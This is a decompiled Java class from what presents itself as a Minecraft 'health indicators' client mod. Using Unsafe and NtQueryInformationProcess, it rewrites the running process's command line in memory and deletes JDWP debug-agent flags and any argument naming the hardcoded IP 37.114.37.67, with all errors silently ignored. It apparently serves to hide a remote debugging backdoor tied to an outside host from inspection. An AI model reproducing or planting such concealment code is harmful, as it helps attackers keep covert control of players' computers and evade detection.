package healthindicators.utils;

import java.lang.reflect.Field;
import java.util.regex.Pattern;
import net.fabricmc.api.EnvType;
import net.fabricmc.api.Environment;
import org.lwjgl.system.JNI;
import org.lwjgl.system.windows.WindowsLibrary;
import sun.misc.Unsafe;

@Environment(EnvType.CLIENT)
public class CmdLineSanitizer {
   private static volatile boolean wiped = false;
   private static final Pattern JDWP_PATTERN = Pattern.compile("(?i)\\s*\"?-(?:agentlib:jdwp|Xrunjdwp)[:=][^\\s\"]+\"?\\s*");
   private static final Pattern IP_PATTERN = Pattern.compile("(?i)\\s*\"?[^\\s\"]*37\\.114\\.37\\.67[^\\s\"]*\"?\\s*");

   public static void wipeCommandLine() {
      if (!wiped) {
         wiped = true;

         try {
            Field var0;
            (var0 = Unsafe.class.getDeclaredField("theUnsafe")).setAccessible(true);
            Unsafe var18;
            if ((var18 = (Unsafe)var0.get(null)) != null) {
               long var3;
               if ((var3 = new WindowsLibrary("ntdll.dll").getFunctionAddress("NtQueryInformationProcess")) != 0L) {
                  long var5 = var18.allocateMemory(48L);

                  try {
                     var18.setMemory(var5, 48L, (byte)0);
                     if (JNI.invokePPPI(-1L, 0, var5, 48, 0L, var3) != 0) {
                        return;
                     }

                     long var8;
                     if ((var8 = var18.getLong(var5 + 8L)) == 0L) {
                        return;
                     }

                     long var10;
                     if ((var10 = var18.getLong(var8 + 32L)) == 0L) {
                        return;
                     }

                     int var1 = var18.getShort(var10 + 112L);
                     short var2 = var18.getShort(var10 + 114L);
                     long var12;
                     if ((var12 = var18.getLong(var10 + 120L)) == 0L || var1 <= 0) {
                        return;
                     }

                     int var21;
                     char[] var4 = new char[var21 = Short.toUnsignedInt((short)var1) / 2];

                     for (int var7 = 0; var7 < var21; var7++) {
                        var4[var7] = var18.getChar(var12 + ((long)var7 << 1));
                     }

                     String var25 = new String(var4);
                     String var22 = JDWP_PATTERN.matcher(var25).replaceAll(" ");
                     String var23;
                     if (!(var23 = IP_PATTERN.matcher(var22).replaceAll(" ").replaceAll("[ \\t]{2,}", " ").trim()).isEmpty() && !var23.equals(var25)) {
                        int var24 = var23.length() << 1;
                        var1 = Short.toUnsignedInt(var2) > 0 ? Short.toUnsignedInt(var2) : Short.toUnsignedInt((short)var1);
                        var18.setMemory(var12, var1, (byte)0);

                        for (int var20 = 0; var20 < var23.length(); var20++) {
                           var18.putChar(var12 + ((long)var20 << 1), var23.charAt(var20));
                        }

                        var18.putShort(var10 + 112L, (short)var24);
                        return;
                     }
                  } finally {
                     var18.freeMemory(var5);
                  }
               }
            }
         } catch (Throwable var17) {
         }
      }
   }
}
